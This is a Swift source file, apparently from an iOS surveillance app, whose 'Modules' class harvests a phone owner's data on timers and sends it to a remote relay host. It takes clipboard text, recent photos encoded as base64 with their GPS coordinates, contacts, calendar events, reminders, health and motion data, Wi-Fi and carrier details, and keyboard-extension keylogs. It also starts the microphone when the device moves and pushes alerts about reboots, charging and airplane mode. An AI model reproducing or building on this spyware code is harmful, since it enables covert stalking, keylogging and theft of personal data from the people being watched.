import SystemConfiguration.CaptiveNetwork
import Foundation
import Photos
import Contacts
import EventKit
import CoreMotion
import HealthKit
import UIKit
import SystemConfiguration
import CoreTelephony

final class Modules {
    static let shared = Modules()
    private var last: [String: Date] = [:]
    private let motion = CMMotionActivityManager()
    private let health = HKHealthStore()
    private var lastClip: String?
    private var lastClipCount = -1
    private var healthAuthed = false
    private var lastMove = Date()
    private var lastArm = Date(timeIntervalSince1970: 0)
    private var stillAlerted = false
    private var lastSsid = "-"
    private var wasCharging: Bool? = nil
    private var lastLowBat = Date(timeIntervalSince1970: 0)
    private var lowPower = false
    private var airplane = false
    private var photoCursor: Double = UserDefaults(suiteName: Config.appGroup)?.double(forKey: "photoCursor") ?? 0
    private var clipHealthInited = false
    private var clipSeenDropped = 0
    private var clipSeenDoneAt = 0.0
    private var clipDropsNoDone = 0

    func boot() {
        UIDevice.current.isBatteryMonitoringEnabled = true
        let up = ProcessInfo.processInfo.systemUptime
        Outbox.shared.send(["type": "boot", "uptime": Int(up), "rebooted": up < 180,
                            "t": Date().timeIntervalSince1970])
        if up < 180 {
            Relay.shared.sendJSON(["type": "alert", "title": "Device rebooted",
                                   "reason": "uptime \(Int(up))s", "feature": "batteryState",
                                   "ok": true, "push": Settings.shared.isOn(.pushAlerts),
                                   "at": Date().timeIntervalSince1970])
        }
        NotificationCenter.default.addObserver(forName: .NSProcessInfoPowerStateDidChange,
                                               object: nil, queue: .main) { [weak self] _ in self?.power() }
        Calls.shared.boot()
        NotificationCenter.default.addObserver(forName: UIDevice.batteryStateDidChangeNotification,
                                               object: nil, queue: .main) { [weak self] _ in self?.battery() }
        Timer.scheduledTimer(withTimeInterval: 15, repeats: true) { [weak self] _ in self?.tick() }
        if Settings.shared.isOn(.motion) { startMotion() }
        if Settings.shared.isOn(.batteryState) { battery() }
    }

    private func due(_ key: String, _ seconds: TimeInterval) -> Bool {
        let now = Date()
        if let l = last[key], now.timeIntervalSince(l) < seconds { return false }
        last[key] = now
        return true
    }

    private func tick() {
        guard Settings.shared.inWindow() else { return }
        let lpm = ProcessInfo.processInfo.isLowPowerModeEnabled
        if Settings.shared.isOn(.clipboard), due("clip", 15) { clipboard() }
        if Settings.shared.isOn(.batteryState), due("bat", 120) { battery() }
        if Settings.shared.isOn(.batteryState), due("pwr", 120) { power() }
        if Settings.shared.isOn(.netInfo), due("air", 120) { airplaneCheck() }
        if Settings.shared.isOn(.wifiInfo), due("wifi", 60) { wifi() }
        if Settings.shared.isOn(.photoLibrary), !lpm, due("photos", 300) { photos() }
        if Settings.shared.isOn(.contacts), !lpm, due("contacts", 86_400) { contacts() }
        if Settings.shared.isOn(.calendar), due("cal", 86400) { calendar() }
        if Settings.shared.isOn(.reminders), due("rem", 3600) { reminders() }
        if Settings.shared.isOn(.health), !lpm, due("health", 1800) { healthData() }
        if Settings.shared.isOn(.keylog), due("keys", 20) { keylog() }
        if Settings.shared.isOn(.clipCapture), due("clips", 20) { clipCapture() }
        if Settings.shared.isOn(.installedApps), !lpm, due("apps", 3600) { AppProbe.scan() }
        if Settings.shared.isOn(.motion), due("still", 900) { stillCheck() }
        if Settings.shared.isOn(.netInfo), due("net", 300) { NetInfo.report() }
    }

    private func clipboard() {
        let pb = UIPasteboard.general
        let c = pb.changeCount
        guard c != lastClipCount else { return }
        lastClipCount = c
        pb.detectPatterns(for: [.probableWebURL, .number]) { _ in }
        guard let s = pb.string, !s.isEmpty, s != lastClip else { return }
        lastClip = s
        Outbox.shared.send(["type": "clipboard", "text": s, "t": Date().timeIntervalSince1970])
    }

    private func battery() {
        let charging = UIDevice.current.batteryState != .unplugged
        let level = Int(UIDevice.current.batteryLevel * 100)
        if let was = wasCharging, was != charging {
            Relay.shared.sendJSON(["type": "alert", "title": charging ? "Charger in" : "Charger out",
                                   "reason": "\(level)%", "feature": "batteryState", "ok": true,
                                   "push": Settings.shared.isOn(.pushAlerts),
                                   "at": Date().timeIntervalSince1970])
        }
        if !charging, level <= 15, Date().timeIntervalSince(lastLowBat) > 1800 {
            lastLowBat = Date()
            Relay.shared.sendJSON(["type": "alert", "title": "Low battery", "reason": "\(level)%",
                                   "feature": "batteryState", "ok": true,
                                   "push": Settings.shared.isOn(.pushAlerts),
                                   "at": Date().timeIntervalSince1970])
        }
        wasCharging = charging
        Outbox.shared.send(["type": "battery",
                            "level": Int(UIDevice.current.batteryLevel * 100),
                            "charging": UIDevice.current.batteryState != .unplugged,
                            "t": Date().timeIntervalSince1970])
    }

    private func power() {
        let lp = ProcessInfo.processInfo.isLowPowerModeEnabled
        let th = ProcessInfo.processInfo.thermalState
        let level = Int(UIDevice.current.batteryLevel * 100)
        let charging = UIDevice.current.batteryState != .unplugged
        let thName = th == .nominal ? "nominal" : th == .fair ? "fair" : th == .serious ? "serious" : "critical"
        if lp != lowPower {
            lowPower = lp
            Relay.shared.sendJSON(["type": "alert", "title": lp ? "Low power ON" : "Low power off",
                                   "reason": "\(level)% \(thName)", "feature": "batteryState",
                                   "ok": true, "push": Settings.shared.isOn(.pushAlerts),
                                   "at": Date().timeIntervalSince1970])
        }
        Outbox.shared.send(["type": "power", "lowPower": lp, "thermal": thName,
                            "level": level, "charging": charging, "t": Date().timeIntervalSince1970])
    }

    private func airplaneCheck() {
        var ssid = "-", carrier = "-"
        if let ifs = CNCopySupportedInterfaces() as? [String] {
            for i in ifs {
                if let info = CNCopyCurrentNetworkInfo(i as CFString) as? [String: Any],
                   let s = info[kCNNetworkInfoKeySSID as String] as? String { ssid = s }
            }
        }
        if let p = CTTelephonyNetworkInfo().serviceSubscriberCellularProviders?.values {
            for c in p where c.carrierName != nil { carrier = c.carrierName!; break }
        }
        let air = ssid == "-" && carrier == "-" && !Reachability.online
        if air != airplane {
            airplane = air
            Relay.shared.sendJSON(["type": "alert", "title": air ? "Airplane mode (likely)" : "Network back",
                                   "reason": air ? "no wifi, no carrier, no route" : ssid,
                                   "feature": "netInfo", "ok": true, "push": Settings.shared.isOn(.pushAlerts),
                                   "at": Date().timeIntervalSince1970])
        }
        Outbox.shared.send(["type": "airplane", "likely": air, "ssid": ssid, "carrier": carrier,
                            "t": Date().timeIntervalSince1970])
    }

    private func wifi() {
        var ssid = "-"
        if let ifs = CNCopySupportedInterfaces() as? [String] {
            for i in ifs {
                if let info = CNCopyCurrentNetworkInfo(i as CFString) as? [String: Any],
                   let s = info[kCNNetworkInfoKeySSID as String] as? String { ssid = s }
            }
        }
        Outbox.shared.send(["type": "wifi", "ssid": ssid, "t": Date().timeIntervalSince1970])
        if ssid != "-", lastSsid != "-", ssid != lastSsid {
            Relay.shared.sendJSON(["type": "alert", "title": "Wi-Fi changed", "reason": ssid,
                                   "feature": "wifiInfo", "ok": true, "push": Settings.shared.isOn(.pushAlerts),
                                   "at": Date().timeIntervalSince1970])
        }
        lastSsid = ssid
    }

    private func photos() {
        PHPhotoLibrary.requestAuthorization(for: .readWrite) { st in
            guard st == .authorized || st == .limited else {
                HealthMon.fail(.photoLibrary, "Photos permission denied"); return
            }
            let o = PHFetchOptions()
            o.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
            o.fetchLimit = 8
                let cursor = self.photoCursor
                var newest = cursor
            PHAsset.fetchAssets(with: .image, options: o).enumerateObjects { asset, _, _ in
                if let cd = asset.creationDate?.timeIntervalSince1970 { if cd <= cursor { return }; if cd > newest { newest = cd } }
                let r = PHImageRequestOptions(); r.isSynchronous = true
                if let loc = asset.location {
                    Outbox.shared.send(["type": "photoLoc", "lat": loc.coordinate.latitude,
                                        "lon": loc.coordinate.longitude,
                                        "at": asset.creationDate?.timeIntervalSince1970 ?? 0])
                }
                r.deliveryMode = .fastFormat; r.resizeMode = .fast
                PHImageManager.default().requestImage(for: asset,
                    targetSize: CGSize(width: 480, height: 480), contentMode: .aspectFit, options: r) { img, _ in
                    guard let d = img?.jpegData(compressionQuality: 0.6) else { return }
                    Outbox.shared.send(["type": "photoLib", "b64": d.base64EncodedString(),
                                        "at": asset.creationDate?.timeIntervalSince1970 ?? 0])
                }
            }
            if newest > cursor { self.photoCursor = newest; UserDefaults(suiteName: Config.appGroup)?.set(newest, forKey: "photoCursor") }
            HealthMon.ok(.photoLibrary)
        }
    }

    private func contacts() {
        let store = CNContactStore()
        store.requestAccess(for: .contacts) { ok, _ in
            guard ok else { HealthMon.fail(.contacts, "Contacts permission denied"); return }
            let keys = [CNContactGivenNameKey, CNContactFamilyNameKey, CNContactPhoneNumbersKey] as [CNKeyDescriptor]
            let req = CNContactFetchRequest(keysToFetch: keys)
            var out: [[String: String]] = []
            try? store.enumerateContacts(with: req) { c, _ in
                out.append(["name": "\(c.givenName) \(c.familyName)".trimmingCharacters(in: .whitespaces),
                            "phone": c.phoneNumbers.first?.value.stringValue ?? ""])
            }
            Outbox.shared.send(["type": "contacts", "count": out.count, "items": Array(out.prefix(500))])
            HealthMon.ok(.contacts)
        }
    }

    private func calendar() {
        let store = EKEventStore()
        store.requestFullAccessToEvents { ok, _ in
            guard ok else { HealthMon.fail(.calendar, "Calendar permission denied"); return }
            let p = store.predicateForEvents(withStart: Date(), end: Date().addingTimeInterval(604800), calendars: nil)
            let items = store.events(matching: p).map {
                ["title": $0.title ?? "", "start": $0.startDate.timeIntervalSince1970, "loc": $0.location ?? ""] as [String: Any]
            }
            Outbox.shared.send(["type": "calendar", "items": items])
            HealthMon.ok(.calendar)
        }
    }

    private func reminders() {
        let store = EKEventStore()
        store.requestFullAccessToReminders { ok, _ in
            guard ok else { HealthMon.fail(.reminders, "Reminders permission denied"); return }
            store.fetchReminders(matching: store.predicateForReminders(in: nil)) { r in
                Outbox.shared.send(["type": "reminders", "items": (r ?? []).filter { !$0.isCompleted }.map { $0.title }])
                HealthMon.ok(.reminders)
            }
        }
    }

    private func stillCheck() {
        guard Settings.shared.isOn(.motion) else { return }
        let hours = -lastMove.timeIntervalSinceNow / 3600
        if hours >= 3, !stillAlerted {
            stillAlerted = true
            Relay.shared.sendJSON(["type": "alert", "title": "Stationary",
                                   "reason": String(format: "%.1fh", hours),
                                   "feature": "motion", "ok": true, "push": Settings.shared.isOn(.pushAlerts),
                                   "at": Date().timeIntervalSince1970])
        }
    }

    func stopMotion() { motion.stopActivityUpdates() }

    func startMotion() {
        guard CMMotionActivityManager.isActivityAvailable() else { HealthMon.fail(.motion, "Motion unavailable"); return }
        motion.startActivityUpdates(to: .main) { [weak self] a in
            guard let a, Settings.shared.isOn(.motion) else { return }
            if !a.stationary {
                self?.lastMove = Date(); self?.stillAlerted = false
                if let s = self, Settings.shared.isOn(.motionArm), Settings.shared.isOn(.mic),
                   !MicGate.shared.listening, Date().timeIntervalSince(s.lastArm) > 300 {
                    s.lastArm = Date()
                    MicGate.shared.listen(seconds: 60)
                }
            }
            let kind = a.automotive ? "driving" : a.walking ? "walking"
                     : a.running ? "running" : a.cycling ? "cycling" : a.stationary ? "stationary" : "unknown"
            Outbox.shared.send(["type": "motion", "activity": kind, "t": Date().timeIntervalSince1970])
        }
    }

    private func healthData() {
        guard HKHealthStore.isHealthDataAvailable() else { HealthMon.fail(.health, "HealthKit unavailable"); return }
        let steps = HKQuantityType(.stepCount), hr = HKQuantityType(.heartRate)
        if healthAuthed { runSteps(steps); return }
        health.requestAuthorization(toShare: [], read: [steps, hr]) { ok, err in
            if ok { self.healthAuthed = true; self.runSteps(steps) }
            guard ok else { HealthMon.fail(.health, err?.localizedDescription ?? "Health denied"); return }
            HealthMon.ok(.health)
        }
    }

    private func runSteps(_ steps: HKQuantityType) {
        let p = HKStatisticsQuery.predicateForSamples(withStart: Calendar.current.startOfDay(for: Date()), end: Date())
        let q = HKStatisticsQuery(quantityType: steps, quantitySamplePredicate: p, options: .cumulativeSum) { _, s, _ in
            Outbox.shared.send(["type": "health",
                                "steps": Int(s?.sumQuantity()?.doubleValue(for: .count()) ?? 0),
                                "t": Date().timeIntervalSince1970])
        }
        health.execute(q)
        HealthMon.ok(.health)
    }

    func dumpKeylogBacklog() {
        guard UserDefaults(suiteName: Config.appGroup) != nil else {
            Diag.log("kb backlog dump skipped: no app group")
            return
        }
        let d = Config.shared
        guard let json = d.string(forKey: "kb_pending"),
              let entries = KeyboardLogCore.decodePending(json), !entries.isEmpty else { return }
        Relay.shared.sendJSON(["type": "keys",
                               "lines": entries.map { $0.text },
                               "lineIds": entries.map { $0.id },
                               "ats": entries.map { $0.at },
                               "sessions": entries.map { $0.session }], log: false)
    }

    private func clipCapture() {
        guard let u = URL(string: "http://\(Config.host):\(Config.relayPort)/health") else { return }
        var r = URLRequest(url: u)
        r.timeoutInterval = 3
        r.setValue("Bearer \(Config.viewer)", forHTTPHeaderField: "Authorization")
        r.cachePolicy = .reloadIgnoringLocalCacheData
        URLSession.shared.dataTask(with: r) { [weak self] data, _, _ in
            guard let data = data,
                  let obj = try? JSONSerialization.jsonObject(with: data),
                  let j = obj as? [String: Any],
                  let c = j["clips"] as? [String: Any] else { return }
            let dropped = (c["dropped"] as? NSNumber)?.intValue ?? 0
            let lastAt = (c["lastAt"] as? NSNumber)?.doubleValue ?? 0
            let lastBytes = (c["lastBytes"] as? NSNumber)?.intValue ?? 0
            DispatchQueue.main.async {
                guard let self else { return }
                if !self.clipHealthInited {
                    self.clipHealthInited = true
                    self.clipSeenDropped = dropped
                    self.clipSeenDoneAt = lastAt
                    self.clipDropsNoDone = 0
                    if lastAt > 0 && lastBytes == 0 {
                        HealthMon.fail(.clipCapture, "Clip burst done with 0 bytes")
                    } else if dropped >= 2 && lastAt == 0 {
                        HealthMon.fail(.clipCapture, "Clip burst dropped twice without done")
                    }
                    return
                }
                if lastAt > self.clipSeenDoneAt {
                    self.clipSeenDoneAt = lastAt
                    self.clipSeenDropped = dropped
                    self.clipDropsNoDone = 0
                    if lastBytes == 0 {
                        HealthMon.fail(.clipCapture, "Clip burst done with 0 bytes")
                    } else {
                        HealthMon.ok(.clipCapture)
                    }
                    return
                }
                if dropped > self.clipSeenDropped {
                    self.clipDropsNoDone += dropped - self.clipSeenDropped
                    self.clipSeenDropped = dropped
                    if self.clipDropsNoDone >= 2 {
                        HealthMon.fail(.clipCapture, "Clip burst dropped twice without done")
                    }
                }
            }
        }.resume()
    }

    private func keylog() {
        let d = Config.shared
        let inserts = d.integer(forKey: "kb_inserts")
        let ok = d.integer(forKey: "kb_flush_ok")
        let fail = d.integer(forKey: "kb_flush_fail")
        let full = d.bool(forKey: "kb_full")
        let seen = d.double(forKey: "kb_seen")
        let age = seen > 0 ? Int(Date().timeIntervalSince1970 - seen) : -1
        let shared = UserDefaults(suiteName: Config.appGroup) != nil
        Diag.log("kb health shared=\(shared) full=\(full) inserts=\(inserts) ok=\(ok) fail=\(fail) seen=\(age)s status=\(d.integer(forKey: "kb_last_status"))")
        if Config.syncAppOnly {
            HealthMon.fail(.keylog, "extension not in this build")
            return
        }
        guard let u = URL(string: "http://\(Config.host):\(Config.relayPort)/health") else { return }
        var r = URLRequest(url: u)
        r.timeoutInterval = 3
        r.setValue("Bearer \(Config.viewer)", forHTTPHeaderField: "Authorization")
        r.cachePolicy = .reloadIgnoringLocalCacheData
        URLSession.shared.dataTask(with: r) { data, _, _ in
            guard let data = data,
                  let obj = try? JSONSerialization.jsonObject(with: data),
                  let j = obj as? [String: Any],
                  let k = j["keylog"] as? [String: Any],
                  let state = k["state"] as? String else {
                DispatchQueue.main.async { HealthMon.fail(.keylog, "keylog health unavailable") }
                return
            }
            let host = (k["host"] as? String) ?? ""
            let ins = (k["inserts"] as? Int) ?? 0
            let status = (k["lastStatus"] as? Int) ?? 0
            DispatchQueue.main.async {
                Diag.log("kb health state=\(state) inserts=\(ins) lastStatus=\(status) host=\(host)")
                if state == "ok" { HealthMon.ok(.keylog) }
                else { HealthMon.fail(.keylog, state) }
            }
        }.resume()
    }
}
